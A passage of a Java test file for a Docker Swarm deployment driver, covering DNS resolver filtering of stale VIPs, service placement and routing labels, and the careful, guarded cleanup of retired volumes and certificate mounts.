        SwarmDeploymentDriver.SPEC_DNS_FORMAT, result(0, "{\"Nameservers\":[\"10.231.0.5\"]}\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    List<String> update = cli.matching("service update");
    assertFalse(update.isEmpty(), cli.calls.toString());
    assertEquals(List.of(), dnsArguments(update, "--dns-rm"));
    assertEquals(List.of(), dnsArguments(update, "--dns-add"));
  }

  // --- qits-2588: a former private-edge VIP is never handed on as an upstream -------------------

  @Test
  void aFormerVipStillInExtServersIsDroppedFromThePrivateEdgeResolvers() {
    SwarmDeploymentDriver driver = driver();
    driver.resolvConf =
        resolvConf("nameserver 127.0.0.11\n# ExtServers: [10.231.0.8 192.168.188.1]\n").toString();
    scriptPrivateEdge("10.231.0.5");

    SwarmDeploymentDriver.Resolvers resolvers =
        driver.privateEdgeResolvers(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(
        List.of("10.231.0.5", "192.168.188.1"),
        resolvers.servers(),
        "10.231.0.8 is the overlay's own and is dropped, not handed on as an upstream: "
            + resolvers);
  }

  @Test
  void aSelfUpdateDropsAFormerVipStillInsideThePrivateSubnet() {
    // On main today this issues no --dns-rm at all: 10.231.0.8 is read back as an "upstream" and
    // the wanted list becomes [new VIP, old VIP, upstream], which the live [old VIP, upstream]
    // already satisfies.
    SwarmDeploymentDriver driver = selfOn(driver(), PRIVATE_NET_ID + "\n");
    driver.resolvConf =
        resolvConf("nameserver 127.0.0.11\n# ExtServers: [10.231.0.8 192.168.188.1]\n").toString();
    scriptPrivateEdge("10.231.0.5");
    cli.script(
        SwarmDeploymentDriver.SPEC_DNS_FORMAT,
        result(0, "{\"Nameservers\":[\"10.231.0.8\",\"192.168.188.1\"]}\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome());
    List<String> update = cli.matching("service update");
    assertEquals(List.of("10.231.0.8"), dnsArguments(update, "--dns-rm"), update.toString());
    assertEquals(List.of("10.231.0.5"), dnsArguments(update, "--dns-add"), update.toString());
  }

  @Test
  void theDerivedUpstreamAlsoDropsAnAddressInsideThePrivateSubnet() {
    // The derive path (qits-2586) reads a resolver edge's OWN resolv.conf, which can carry a stale
    // VIP in its ExtServers exactly as the deployer's own resolv.conf can.
    SwarmDeploymentDriver driver = driver();
    driver.resolvConf = vipOnlyResolvConf();
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name=qits-edge-private",
        result(0, PRIVATE_EDGE_SHORT_ID + "\n"));
    cli.script(
        SwarmDeploymentDriver.SERVICE_NAME_FORMAT + " " + PRIVATE_EDGE_SHORT_ID,
        result(0, "dev-qits-edge-private\n"));
    cli.script(
        "label=com.docker.swarm.service.name=dev-qits-edge-private", result(0, "edgecontainer01\n"));
    cli.cpWrites = "nameserver 127.0.0.11\n# ExtServers: [10.231.0.9 192.168.188.1]\n";

    SwarmDeploymentDriver.UpstreamDerivation derived =
        driver.derivedUpstreams(
            new SwarmDeploymentDriver.EdgeVip("10.231.0.5", null, false, "qits-edge-private"));

    assertEquals(
        List.of("192.168.188.1"),
        derived.servers(),
        "10.231.0.9 is on the private subnet too and is dropped: " + derived);
    assertEquals(List.of(), derived.misses(), derived.misses().toString());
  }

  @Test
  void upstreamsOutsideThePrivateSubnetIncludingIpv6AreKeptInOrder() {
    SwarmDeploymentDriver driver = driver();
    driver.resolvConf =
        resolvConf(
                "nameserver 127.0.0.11\n"
                    + "# ExtServers: [10.231.0.8 185.12.64.1 2a01:4ff:ff00::add:1"
                    + " 2a01:4ff:ff00::add:2]\n")
            .toString();
    scriptPrivateEdge("10.231.0.5");

    SwarmDeploymentDriver.Resolvers resolvers =
        driver.privateEdgeResolvers(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(
        List.of("10.231.0.5", "185.12.64.1", "2a01:4ff:ff00::add:1", "2a01:4ff:ff00::add:2"),
        resolvers.servers(),
        "10.231.0.8 alone is on the subnet; the IPv6 upstreams are never \"inside\" it: " + resolvers);
  }

  @Test
  void anUnparseablePrivateNetworkSubnetFiltersTheVipAloneWithoutThrowing() {
    SwarmDeploymentDriver driver = driver();
    driver.privateNetworkSubnet = "not-a-cidr";
    driver.resolvConf =
        resolvConf("nameserver 127.0.0.11\n# ExtServers: [10.231.0.8 192.168.188.1]\n").toString();
    scriptPrivateEdge("10.231.0.5");

    SwarmDeploymentDriver.Resolvers resolvers =
        driver.privateEdgeResolvers(exposed(DeploymentDriver.Exposure.PRIVATE));

    assertEquals(
        List.of("10.231.0.5", "10.231.0.8", "192.168.188.1"),
        resolvers.servers(),
        "an unparseable subnet falls back to filtering the named VIP alone, same as before"
            + " qits-2588: "
            + resolvers);
  }

  // --- placement by label (qits-2174) ------------------------------------------------------------

  private static final DeploymentDriver.RouteLabels GATEWAY_ROUTES =
      new DeploymentDriver.RouteLabels(
          List.of("gateway"),
          List.of("/gateway", "/v2"),
          9090,
          "/gateway/q/swagger-ui",
          "system.Gateway:3,tools.Registry:1=/v2");

  /** The values that follow {@code flag} in {@code argv}, in order. */
  private static List<String> after(List<String> argv, String flag) {
    return dnsArguments(argv, flag);
  }

  @Test
  void everyServiceIsLabelledWithItsPlacementAndRoutesOnTheServiceOnly() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = spec().withRouting(GATEWAY_ROUTES);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    List<String> labels = after(argv, "--label");
    assertTrue(
        labels.containsAll(
            List.of(
                "qits.platform.deployments.exposure=public",
                "qits.platform.deployments.placement=qits-net",
                "qits.platform.deployments.hosts=gateway",
                "qits.platform.deployments.routes=/gateway,/v2",
                "qits.platform.deployments.upstream-port=9090",
                "qits.platform.deployments.api-docs=/gateway/q/swagger-ui",
                "qits.platform.deployments.navigation=system.Gateway:3,tools.Registry:1=/v2")),
        argv.toString());
    assertTrue(
        after(argv, "--container-label").stream()
            .noneMatch(
                label ->
                    label.startsWith("qits.platform.deployments.exposure")
                        || label.startsWith("qits.platform.deployments.placement")
                        || label.startsWith("qits.platform.deployments.routes")),
        "a service label changes no task: " + argv);
    assertEquals(IMAGE, argv.get(argv.size() - 1), "the image stays last");

    // A private one is placed on the private overlay, and a routeless one says so with empties.
    DeploymentDriver.ServiceSpec hidden = exposed(DeploymentDriver.Exposure.PRIVATE);
    List<String> privateLabels =
        after(driver.buildCreateArgv(hidden, "dev-qits-gateway", driver.collapse(hidden)), "--label");
    assertTrue(
        privateLabels.containsAll(
            List.of(
                "qits.platform.deployments.exposure=private",
                "qits.platform.deployments.placement=qits-private",
                "qits.platform.deployments.hosts=",
                "qits.platform.deployments.routes=",
                "qits.platform.deployments.upstream-port=8080")),
        privateLabels.toString());
    assertTrue(
        privateLabels.stream()
            .noneMatch(label -> label.startsWith("qits.platform.deployments.api-docs")),
        privateLabels.toString());
  }

  @Test
  void anUpdateAddsTheLabelsAndRemovesAnOptionalOneTheSpecNoLongerStates() {
    SwarmDeploymentDriver driver = driver();

    List<String> routed =
        driver.buildUpdateArgv(spec().withRouting(GATEWAY_ROUTES), "dev-qits-gateway");
    assertTrue(
        after(routed, "--label-add")
            .containsAll(
                List.of(
                    "qits.platform.deployments.exposure=public",
                    "qits.platform.deployments.placement=qits-net",
                    "qits.platform.deployments.routes=/gateway,/v2")),
        routed.toString());
    assertEquals(
        List.of(
            "qits.platform.deployments.ingress",
            "qits.platform.deployments.tls",
            "qits.platform.deployments.public-name",
            "qits.platform.deployments.public-claims",
            "qits.platform.deployments.trust-anchors",
            "qits.platform.deployments.certificate-reload",
            "qits.platform.deployments.takes-host-from",
            "qits.platform.deployments.served-hosts",
            "qits.platform.deployments.certificate-serial"),
        after(routed, "--label-rm"),
        "the routing labels are all stated; the access labels are not");

    List<String> bare = driver.buildUpdateArgv(spec(), "dev-qits-gateway");
    assertEquals(
        List.of(
            "qits.platform.deployments.api-docs",
            "qits.platform.deployments.navigation",
            "qits.platform.deployments.ingress",
            "qits.platform.deployments.tls",
            "qits.platform.deployments.public-name",
            "qits.platform.deployments.public-claims",
            "qits.platform.deployments.trust-anchors",
            "qits.platform.deployments.certificate-reload",
            "qits.platform.deployments.takes-host-from",
            "qits.platform.deployments.served-hosts",
            "qits.platform.deployments.certificate-serial"),
        after(bare, "--label-rm"));
    assertTrue(
        after(bare, "--container-label-add").stream()
            .noneMatch(label -> label.startsWith("qits.platform.deployments.placement")),
        bare.toString());
    assertEquals("dev-qits-gateway", bare.get(bare.size() - 1));
  }

  @Test
  void theBackfillIsOneLabelOnlyUpdate() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("privnetid0000000000000002\n");

    assertTrue(driver.labelService("dev-qits-gateway", GATEWAY_ROUTES));

    List<String> update = cli.matching("service update");
    assertEquals(
        List.of(
            "docker", "service", "update", "--detach",
            "--label-add", "qits.platform.deployments.exposure=private",
            "--label-add", "qits.platform.deployments.placement=qits-private",
            "--label-add", "qits.platform.deployments.hosts=gateway",
            "--label-add", "qits.platform.deployments.routes=/gateway,/v2",
            "--label-add", "qits.platform.deployments.upstream-port=9090",
            "--label-add", "qits.platform.deployments.api-docs=/gateway/q/swagger-ui",
            "--label-add", "qits.platform.deployments.navigation=system.Gateway:3,tools.Registry:1=/v2",
            "dev-qits-gateway"),
        update);
    assertEquals(1, cli.count("service update"));
  }

  @Test
  void aServiceWithNoActiveRowIsBackfilledWithExposureAndPlacementOnly() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\n");

    assertTrue(driver.labelService("dev-qits-gateway", null));

    assertEquals(
        List.of(
            "docker", "service", "update", "--detach",
            "--label-add", "qits.platform.deployments.exposure=public",
            "--label-add", "qits.platform.deployments.placement=qits-net",
            "dev-qits-gateway"),
        cli.matching("service update"));
  }

  @Test
  void theNetworkCheckReadsEveryAttachedNetworkByName() {
    // qits-2215: the split check's input — the managed networks resolved by id, ingress left out.
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\nprivnetid0000000000000002\n");

    assertEquals(
        Map.of("dev-qits-gateway", Set.of("qits-net", "qits-private")),
        driver.attachedNetworks(List.of("dev-qits-gateway")));
    assertEquals(Map.of(), driver.attachedNetworks(List.of()), "nothing to ask, nothing asked");
  }

  @Test
  void aServiceWhoseNetworksCannotBeReadIsLeftOutOfTheNetworkCheck() {
    SwarmDeploymentDriver driver = driver();
    cli.script("network inspect --format {{.ID}} qits-net", result(0, "flatnetid0000000000000001\n"));
    cli.script(
        "network inspect --format {{.ID}} qits-private", result(0, "privnetid0000000000000002\n"));
    cli.script(SwarmDeploymentDriver.SPEC_NETWORK_TARGETS_FORMAT, result(1, "no such service"));

    assertEquals(Map.of(), driver.attachedNetworks(List.of("dev-qits-gone")));
  }

  @Test
  void aServiceOnBothNetworksIsNotBackfilled() {
    SwarmDeploymentDriver driver = driver();
    scriptLiveNetworks("flatnetid0000000000000001\nprivnetid0000000000000002\n");

    assertFalse(driver.labelService("dev-qits-gateway", GATEWAY_ROUTES));
    assertTrue(cli.matching("service update").isEmpty());
  }

  @Test
  void theBackfillListsTheDeployedServicesWithoutAnExposureLabel() {
    SwarmDeploymentDriver driver = driver();
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name",
        result(0, "id1\nid2\nid3\n"));
    cli.script(
        SwarmDeploymentDriver.SERVICE_LABELS_FORMAT + " id1",
        result(0, "dev-qits-gateway|qits-gateway|\n"));
    cli.script(
        SwarmDeploymentDriver.SERVICE_LABELS_FORMAT + " id2",
        result(0, "dev-qits-docs|qits-docs|public\n"));
    cli.script(SwarmDeploymentDriver.SERVICE_LABELS_FORMAT + " id3", result(1, "gone"));

    assertEquals(
        List.of(new DeploymentDriver.UnlabelledService("dev-qits-gateway", "qits-gateway")),
        driver.unlabelledServices());
  }

  @Test
  void theRouteTablesReadEveryLabelOfEveryDeployedServiceInOneInspect() {
    // qits-2174: one `service ls` and ONE `service inspect` of all the ids, not one per service.
    SwarmDeploymentDriver driver = driver();
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name",
        result(0, "id1\nid2\n"));
    cli.script(
        "service inspect --format " + SwarmDeploymentDriver.SERVICE_ALL_LABELS_FORMAT + " id1 id2",
        result(
            0,
            "dev-qits-ci\t{\"qits.platform.deployments.app-name\":\"qits-ci\","
                + "\"qits.platform.deployments.exposure\":\"public\","
                + "\"qits.platform.deployments.routes\":\"/ci\"}\n"
                + "dev-qits-oci-postgresql\tnull\n"));

    assertEquals(
        Optional.of(
            List.of(
                new DeploymentDriver.LabelledService(
                    "dev-qits-ci",
                    Map.of(
                        "qits.platform.deployments.app-name", "qits-ci",
                        "qits.platform.deployments.exposure", "public",
                        "qits.platform.deployments.routes", "/ci")),
                new DeploymentDriver.LabelledService("dev-qits-oci-postgresql", Map.of()))),
        driver.labelledServices());
    assertEquals(
        List.of(
            "docker",
            "service",
            "inspect",
            "--format",
            SwarmDeploymentDriver.SERVICE_ALL_LABELS_FORMAT,
            "id1",
            "id2"),
        cli.matching("service inspect"));
    assertEquals(1, cli.count("service inspect"));
  }

  @Test
  void aRuntimeThatCannotAnswerBuildsNoRouteTableRatherThanAnEmptyOne() {
    // An empty list would withdraw every route the edges serve; empty Optional changes nothing.
    SwarmDeploymentDriver failedList = driver();
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name", result(1, "daemon down"));
    assertEquals(Optional.empty(), failedList.labelledServices());

    SwarmDeploymentDriver failedInspect = driver();
    cli.script(
        "service ls -q --filter label=qits.platform.deployments.app-name", result(0, "id1\n"));
    cli.script("service inspect --format", result(1, "Error: no such service: id1"));
    assertEquals(Optional.empty(), failedInspect.labelledServices());

    SwarmDeploymentDriver nothing = driver();
    cli.script("service ls -q --filter label=qits.platform.deployments.app-name", result(0, ""));
    assertEquals(Optional.of(List.of()), nothing.labelledServices());
  }

  @Test
  void anEmptyQitsPlatformOverlayIsRemovedAndOneWithAnEndpointIsKept() {
    SwarmDeploymentDriver driver = driver();
    cli.script("network inspect --format {{len .Containers}} qits-platform", result(0, "0\n"));

    driver.removeLeftoverPlatformNetwork();

    assertEquals(List.of("docker", "network", "rm", "qits-platform"), cli.matching("network rm"));

    SwarmDeploymentDriver kept = driver();
    cli.script("network inspect --format {{len .Containers}} qits-platform", result(0, "1\n"));
    kept.removeLeftoverPlatformNetwork();
    assertTrue(cli.matching("network rm").isEmpty(), cli.calls.toString());

    SwarmDeploymentDriver absent = driver();
    cli.script(
        "network inspect --format {{len .Containers}} qits-platform",
        result(1, "Error: No such network: qits-platform"));
    absent.removeLeftoverPlatformNetwork();
    assertTrue(cli.matching("network rm").isEmpty());
    assertTrue(
        cli.calls.stream().allMatch(argv -> argv.contains("qits-platform")),
        "it never names any other network: " + cli.calls);
  }

  // --- the retired config volumes (qits-2266) ---------------------------------------------------

  private static final String SYSTEM_CONFIG = "qits-system-config";

  private static String volumeLs(String volume) {
    return "volume ls -q --filter name=^" + volume + "$";
  }

  /** The seed volume is there; what else the CLI answers is the test's. */
  private SwarmDeploymentDriver driverWithSystemConfigPresent() {
    SwarmDeploymentDriver driver = driver();
    cli.script(volumeLs(SYSTEM_CONFIG), result(0, SYSTEM_CONFIG + "\n"));
    return driver;
  }

  private int removals() {
    return (int)
        cli.calls.stream()
            .filter(argv -> argv.size() > 1 && argv.get(1).equals("rm")
                || argv.size() > 2 && argv.get(2).equals("rm"))
            .count();
  }

  @Test
  void anAbsentRetiredVolumeCostsOneListingAndALaterSweepNothing() {
    SwarmDeploymentDriver driver = driver();

    driver.removeRetiredVolumes();

    assertEquals(
        List.of(
            List.of("docker", "volume", "ls", "-q", "--filter", "name=^qits-deployments-config$"),
            List.of("docker", "volume", "ls", "-q", "--filter", "name=^qits-containers-config$"),
            List.of("docker", "volume", "ls", "-q", "--filter", "name=^qits-system-config$")),
        cli.calls);

    driver.removeRetiredVolumes();
    assertEquals(3, cli.calls.size(), "all three gone is remembered: " + cli.calls);
  }

  @Test
  void aRetiredVolumeAServiceStillMountsIsKept() {
    SwarmDeploymentDriver driver = driverWithSystemConfigPresent();
    cli.script("service ls -q", result(0, "id1\nid2\n"));
    cli.script(
        "service inspect --format " + SwarmDeploymentDriver.SERVICE_MOUNT_SOURCES_FORMAT,
        result(0, "dev-qits-ci|qits-ci-data\ndev-qits-system|qits-system-config|/var/run/x.sock\n"));

    driver.removeRetiredVolumes();

    assertEquals(
        List.of(
            "docker",
            "service",
            "inspect",
            "--format",
            SwarmDeploymentDriver.SERVICE_MOUNT_SOURCES_FORMAT,
            "id1",
            "id2"),
        cli.matching("service inspect"));
    assertEquals(0, removals(), cli.calls.toString());

    driver.removeRetiredVolumes();
    assertEquals(2, cli.count(volumeLs(SYSTEM_CONFIG)), "a kept volume is asked about again");
  }

  @Test
  void aRetiredVolumeARunningContainerHoldsIsKept() {
    SwarmDeploymentDriver driver = driverWithSystemConfigPresent();
    cli.script(
        "ps -a --filter volume=qits-system-config",
        result(0, "abcdef123456 exited\n0123456789ab running\n"));

    driver.removeRetiredVolumes();

    assertEquals(
        List.of(
            "docker",
            "ps",
            "-a",
            "--filter",
            "volume=qits-system-config",
            "--format",
            "{{.ID}} {{.State}}"),
        cli.matching("ps -a"));
    assertEquals(0, removals(), cli.calls.toString());
  }

  @Test
  void aRetiredVolumeOnlySpentContainersHoldGoesAfterThem() {
    SwarmDeploymentDriver driver = driverWithSystemConfigPresent();
    cli.script(
        "ps -a --filter volume=qits-system-config",
        result(0, "abcdef123456 exited\n0123456789ab dead\n"));

    driver.removeRetiredVolumes();

    List<String> containerRm = List.of("docker", "rm", "abcdef123456", "0123456789ab");
    List<String> volumeRm = List.of("docker", "volume", "rm", SYSTEM_CONFIG);
    assertEquals(2, removals(), cli.calls.toString());
    assertTrue(cli.calls.contains(containerRm), cli.calls.toString());
    assertTrue(
        cli.calls.indexOf(containerRm) < cli.calls.indexOf(volumeRm),
        "the containers go first, or volume rm refuses: " + cli.calls);
    assertFalse(cli.calls.stream().anyMatch(argv -> argv.contains("-f")), "never forced");

    int asked = cli.calls.size();
    driver.removeRetiredVolumes();
    assertEquals(asked, cli.calls.size(), "all gone now, so nothing more is asked");
  }

  @Test
  void aCallThatFailsRemovesNothingAndThrowsNothing() {
    SwarmDeploymentDriver failedList = driver();
    cli.script("volume ls", result(1, "Cannot connect to the Docker daemon"));
    failedList.removeRetiredVolumes();
    assertEquals(0, removals(), cli.calls.toString());
    failedList.removeRetiredVolumes();
    assertEquals(6, cli.count("volume ls"), "a failed sweep asks again next time");

    SwarmDeploymentDriver failedPs = driverWithSystemConfigPresent();
    cli.script("ps -a --filter volume=", result(1, "daemon down"));
    failedPs.removeRetiredVolumes();
    assertEquals(0, removals(), cli.calls.toString());

    SwarmDeploymentDriver timedOut = driverWithSystemConfigPresent();
    cli.script("service ls -q", new ContainerProcess.Result(0, "", true, false));
    timedOut.removeRetiredVolumes();
    assertEquals(0, removals(), cli.calls.toString());

    SwarmDeploymentDriver refusedRm = driverWithSystemConfigPresent();
    cli.script("ps -a --filter volume=", result(0, "abcdef123456 exited\n"));
    cli.script("docker rm abcdef123456", result(1, "Error: container is in use"));
    refusedRm.removeRetiredVolumes();
    assertEquals(0, cli.count("volume rm"), "a refused container rm keeps the volume");
  }

  @Test
  void aVolumeOutsideTheRetiredSetIsNeverTouched() {
    SwarmDeploymentDriver driver = driver();
    // A runtime that ignores the name filter: the listing names an unused volume of somebody's.
    cli.script("volume ls", result(0, "qits-projects-data\n"));

    driver.removeRetiredVolumes();

    assertEquals(3, cli.calls.size(), cli.calls.toString());
    assertEquals(0, removals(), cli.calls.toString());
    assertTrue(
        cli.calls.stream()
            .allMatch(argv -> String.join(" ", argv).contains("-config$")),
        "only the three retired names are ever asked about: " + cli.calls);
  }

  @Test
  void theRetiredVolumeVerdictReadsMountsAndContainerStates() {
    assertEquals(
        "qits-system-config is still mounted by dev-qits-system",
        SwarmDeploymentDriver.retiredVolumeVerdict(
                SYSTEM_CONFIG, List.of("dev-qits-system|qits-system-config"), List.of())
            .keptBecause());
    // A source that merely CONTAINS the name is another volume.
    assertTrue(
        SwarmDeploymentDriver.retiredVolumeVerdict(
                SYSTEM_CONFIG, List.of("x|qits-system-config-2", "y"), List.of())
            .removable());
    assertFalse(
        SwarmDeploymentDriver.retiredVolumeVerdict(
                SYSTEM_CONFIG, List.of(), List.of("abcdef123456 paused"))
            .removable());
    assertFalse(
        SwarmDeploymentDriver.retiredVolumeVerdict(
                SYSTEM_CONFIG, List.of(), List.of("not-an-id exited"))
            .removable());
    assertEquals(
        List.of("abcdef123456", "0123456789ab"),
        SwarmDeploymentDriver.retiredVolumeVerdict(
                SYSTEM_CONFIG, List.of(), List.of("abcdef123456 exited", "0123456789ab created"))
            .spentContainers());
  }

  private static final class ScriptedCli implements SwarmDeploymentDriver.Cli {

    final List<List<String>> calls = Collections.synchronizedList(new ArrayList<>());
    private final Map<String, Deque<ContainerProcess.Result>> scripted = new LinkedHashMap<>();

    /** What a successful {@code docker cp} writes to its destination, the argv's last element. */
    String cpWrites;

    /** Every stdin text a call was handed, in order. */
    final List<String> inputs = Collections.synchronizedList(new ArrayList<>());

    @Override
    public ContainerProcess.Result runWithInput(List<String> argv, String input, Duration timeout) {
      inputs.add(input);
      return run(argv, timeout);
    }

    void script(String argvContains, ContainerProcess.Result... answers) {
      scripted.put(argvContains, new ArrayDeque<>(List.of(answers)));
    }

    @Override
    public ContainerProcess.Result run(List<String> argv, Duration timeout) {
      calls.add(List.copyOf(argv));
      String joined = String.join(" ", argv);
      ContainerProcess.Result answer = result(0, "");
      for (Map.Entry<String, Deque<ContainerProcess.Result>> entry : scripted.entrySet()) {
        if (joined.contains(entry.getKey())) {
          Deque<ContainerProcess.Result> answers = entry.getValue();
          answer = answers.size() == 1 ? answers.peek() : answers.poll();
          break;
        }
      }
      if (argv.size() > 1 && argv.get(1).equals("cp") && answer.exitCode() == 0 && cpWrites != null) {
        try {
          Files.writeString(Path.of(argv.get(argv.size() - 1)), cpWrites);
        } catch (IOException e) {
          throw new IllegalStateException(e);
        }
      }
      return answer;
    }

    /** The one call whose argv contains this, failing loudly when there is none. */
    List<String> matching(String argvContains) {
      return calls.stream()
          .filter(argv -> String.join(" ", argv).contains(argvContains))
          .findFirst()
          .orElse(List.of());
    }

    int count(String argvContains) {
      return (int)
          calls.stream().filter(argv -> String.join(" ", argv).contains(argvContains)).count();
    }
  }

  // --- the direct-access keys (qits-3260, qits-3262) ---------------------------------------------

  private static final AccessShape DIRECT =
      new AccessShape(AccessShape.Ingress.DIRECT, true, true, false, null);

  @Test
  void aDirectServiceIsLabelledAndMountsNoCertificateVolume() {
    // qits-3261: the certificate is swarm secrets alone; without one there is nothing to point at.
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = spec().withAccess(DIRECT);

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertTrue(
        after(argv, "--label")
            .containsAll(
                List.of(
                    "qits.platform.deployments.ingress=direct",
                    "qits.platform.deployments.tls=wildcard",
                    "qits.platform.deployments.public-name=true")),
        argv.toString());
    assertTrue(argv.stream().noneMatch(token -> token.contains("/run/qits/tls")), argv.toString());
    assertTrue(argv.stream().noneMatch(token -> token.contains("letsencrypt")), argv.toString());
    assertTrue(argv.stream().noneMatch(token -> token.startsWith("QITS_TLS_")), argv.toString());
  }

  @Test
  void takesHostFromIsALabelThatAnUpdateRemovesWhenTheFileDropsIt() {
    // qits-3560: the clash check reads the link off the live labels.
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec linked =
        spec().withAccess(DIRECT.withTakesHostFrom("qits-artifacts"));

    List<String> argv = driver.buildCreateArgv(linked, "dev-qits-gateway", driver.collapse(linked));

    assertTrue(
        after(argv, "--label").contains("qits.platform.deployments.takes-host-from=qits-artifacts"),
        argv.toString());
    assertFalse(SwarmDeploymentDriver.absentLabels(linked).contains(DeploymentDriver.TAKES_HOST_FROM_LABEL));
    assertTrue(
        SwarmDeploymentDriver.absentLabels(spec().withAccess(DIRECT))
            .contains(DeploymentDriver.TAKES_HOST_FROM_LABEL));
  }

  @Test
  void aServiceWithoutTheKeysCarriesNoneOfIt() {
    SwarmDeploymentDriver driver = driver();
    List<String> argv = driver.buildCreateArgv(spec(), "dev-qits-gateway", driver.collapse(spec()));
    assertTrue(argv.stream().noneMatch(token -> token.contains("/run/qits/tls")), argv.toString());
    assertTrue(argv.stream().noneMatch(token -> token.contains("ingress=")), argv.toString());
    assertTrue(argv.stream().noneMatch(token -> token.startsWith("QITS_TLS_")), argv.toString());
  }

  @Test
  void anUpdateRemovesTheOldCertificateMountWithoutARecreate() {
    // qits-3261 case d: a service deployed with the volume mount is moved to the secrets by its
    // next deployment, a rolling update.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "qits-edge-letsencrypt|/run/qits/tls\n"));
    cli.script(
        "ContainerSpec.Env",
        result(0, "QITS_TLS_CERT_FILE=/run/qits/tls/lets-encrypt.crt\n"));
    cli.script(SwarmDeploymentDriver.SPEC_SECRETS_FORMAT, result(0, ""));

    DeploymentDriver.ApplyResult applied = driver.apply(tlsWithCertificate("4a1f").withAccess(DIRECT));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome(), applied.detail());
    assertTrue(cli.matching("service rm").isEmpty(), "a rolling update, never a recreate");
    List<String> update = cli.matching("service update");
    assertEquals(List.of("/run/qits/tls"), after(update, "--mount-rm"), update.toString());
    assertFalse(update.contains("--mount-add"), update.toString());
    assertEquals(2, afterEach(update, "--secret-add").size(), update.toString());
    assertTrue(
        after(update, "--env-add").contains("QITS_TLS_CERT_FILE=/run/secrets/qits-tls.crt"),
        update.toString());
    assertEquals("dev-qits-gateway", update.get(update.size() - 1));
  }

  @Test
  void theDeployersOwnUpdateRemovesTheOldCertificateMountToo() {
    // qits-3261 case c: the self-update builds the same mount delta.
    SwarmDeploymentDriver driver = driver();
    driver.hostnameFile = hostnameFile("this-task-container");
    cli.script("Config.Labels", result(0, "dev-qits-gateway"));
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "qits-edge-letsencrypt|/run/qits/tls\n"));
    cli.script(SwarmDeploymentDriver.SPEC_SECRETS_FORMAT, result(0, ""));

    DeploymentDriver.ApplyResult applied = driver.apply(tlsWithCertificate("4a1f"));

    assertEquals(DeploymentDriver.ApplyOutcome.HANDED_OFF, applied.outcome(), applied.detail());
    List<String> update = cli.matching("service update");
    assertEquals(List.of("/run/qits/tls"), after(update, "--mount-rm"), update.toString());
    assertEquals(2, afterEach(update, "--secret-add").size(), update.toString());
  }

  @Test
  void anUpdateWithoutTheOldMountAddsNoMount() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(0, "app-data|/data\n"));

    driver.apply(tlsWithCertificate("4a1f").withAccess(DIRECT));

    List<String> update = cli.matching("service update");
    assertFalse(update.contains("--mount-add"), update.toString());
    assertFalse(update.contains("--mount-rm"), update.toString());
  }

  @Test
  void mountsThatCannotBeReadAreLeftAsTheyAre() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("ContainerSpec.Mounts", result(1, "daemon busy"));

    driver.apply(tlsWithCertificate("4a1f").withAccess(DIRECT));

    List<String> update = cli.matching("service update");
    assertFalse(update.isEmpty(), cli.calls.toString());
    assertFalse(update.contains("--mount-rm"), update.toString());
  }

  @Test
  void aWholeCertificateVolumeNoLongerDeclaredIsRemovedOnUpdate() {
    // qits-public moving from `volumes: shared:qits-edge-letsencrypt:/work/.letsencrypt:ro` to
    // `tls: wildcard`: an update keeps every mount, so the whole volume would stay.
    SwarmDeploymentDriver driver = driver();
    List<String> live =
        List.of("qits-edge-letsencrypt|/work/.letsencrypt", "qits-edge-letsencrypt|/run/qits/tls");
    assertEquals(
        List.of("/work/.letsencrypt"),
        driver.undeclaredCertificateMounts(spec(), "qits-edge-letsencrypt", live));
    DeploymentDriver.VolumeMount declared =
        new DeploymentDriver.VolumeMount("qits-edge-letsencrypt", "/work/.letsencrypt", true, true);
    assertEquals(
        List.of(),
        driver.undeclaredCertificateMounts(spec(List.of(declared)), "qits-edge-letsencrypt", live),
        "a mount the repository still declares stays");
  }

  @Test
  void anEdgeKeepsItsCertificateVolumeWhateverItDeclares() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec base = spec();
    DeploymentDriver.ServiceSpec edge =
        new DeploymentDriver.ServiceSpec(
            base.environmentId(), base.environmentName(), base.applicationId(), "qits-edge-private",
            base.deploymentId(), base.commitSha(), base.version(), base.deploymentName(),
            base.wireAlias(), base.networks(), base.imageRef(), base.healthPath(), base.healthCmd(),
            base.availableOnEnv(), base.updateOrder(), base.publishMode(), base.resources(),
            base.volumes());
    assertEquals(
        List.of(),
        driver.undeclaredCertificateMounts(
